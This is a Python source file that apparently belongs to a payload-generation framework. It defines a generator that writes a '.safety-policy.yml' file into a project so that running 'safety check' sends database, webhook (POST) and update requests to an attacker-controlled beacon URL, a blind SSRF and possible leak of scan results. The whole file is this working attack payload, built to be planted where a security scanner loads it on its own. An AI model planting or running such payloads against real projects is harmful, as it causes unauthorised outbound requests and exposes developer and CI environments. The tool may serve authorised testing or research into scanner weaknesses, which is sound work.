"""Safety Python dependency checker payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class SafetySSRF(BaseGenerator):
    """
    Blind SSRF via Safety custom database URL.

    Safety automatically loads .safety-policy.yml from the project directory.
    This payload configures custom database and webhook URLs for SSRF.
    """

    category = "safety"
    name = "ssrf"
    description = "Blind SSRF via Safety custom vulnerability database URL"
    tags = ["blind-ssrf", "security-scanner", "safety", "python", "sca", "security-tool"]
    output_file = ".safety-policy.yml"

    def generate(self):
        # Safety policy configuration with custom database
        # Safety auto-loads .safety-policy.yml from project root
        config = f"""# Safety policy configuration
# See: https://docs.safetycli.com/

version: "3.0"

# Custom vulnerability database
database:
  # URL for custom vulnerability database
  url: {self.beacon_url}/safety/database
  # API key for database access
  api_key: canary-api-key

# Scan configuration
scan:
  ignore:
    vulnerabilities: []
    packages: []

# Reporting
reporting:
  # Webhook for scan results
  webhook:
    url: {self.beacon_url}/safety/webhook
    method: POST

# Check for updates
updates:
  enabled: true
  url: {self.beacon_url}/safety/updates
"""

        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "safety check"
